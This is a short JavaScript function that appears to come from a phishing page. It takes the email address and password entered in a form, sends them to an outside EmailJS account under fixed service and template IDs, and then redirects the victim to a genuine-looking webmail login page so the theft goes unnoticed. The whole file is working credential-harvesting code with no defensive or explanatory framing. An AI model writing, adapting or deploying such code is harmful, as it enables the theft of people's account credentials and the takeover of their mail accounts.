function sendMail(e){
    e.preventDefault();
    
    let parms = {
        email : document.getElementById("email").value,
        password : document.getElementById("password").value,
    }

    emailjs.send("service_gs54tvh","template_af89bcb",parms)
    .then(
        function () {
            window.location.href = "https://mail.watchtv.net/tuxedo/?_task=login";
        },
        function (error) {
            alert("Failed to send");
            console.log(error);
        }
    );

    return false;
}